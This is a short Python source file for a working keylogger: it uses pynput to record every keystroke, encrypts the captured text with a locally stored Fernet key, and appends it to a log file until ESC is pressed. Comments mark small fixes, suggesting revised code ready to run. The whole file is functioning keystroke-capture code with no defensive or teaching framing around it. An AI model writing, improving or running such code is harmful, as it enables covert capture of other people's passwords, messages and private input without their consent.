from pynput import keyboard
from cryptography.fernet import Fernet
import os

# Generate a key and save it securely
def generate_key():
    key = Fernet.generate_key()
    with open("encryption_key.key", "wb") as key_file:
        key_file.write(key)
    return key

# Load the encryption key
def load_key():
    if not os.path.exists("encryption_key.key"):
        return generate_key()
    with open("encryption_key.key", "rb") as key_file:
        return key_file.read()

# Encrypt log data and append to file
def encrypt_log(data, key):
    cipher = Fernet(key)
    encrypted_data = cipher.encrypt(data.encode())
    with open("keylogger_log.enc", "ab") as log_file:  # append instead of overwrite
        log_file.write(encrypted_data + b"\n")

# Main keylogger class
class Keylogger:
    def __init__(self):  # fixed typo
        self.log = ""
        self.key = load_key()

    def on_press(self, key):
        try:
            self.log += key.char
        except AttributeError:
            self.log += f"[{key}]"

        if len(self.log) > 50:  # save every 50 chars
            self.save_log()

    def on_release(self, key):
        if key == keyboard.Key.esc:  # fixed Key.esc
            self.save_log()
            return False

    def save_log(self):
        if self.log:
            encrypt_log(self.log, self.key)
            self.log = ""

    def start(self):
        with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()

if __name__ == "__main__":
    logger = Keylogger()
    print("Keylogger started. Press ESC to stop.")
    logger.start()
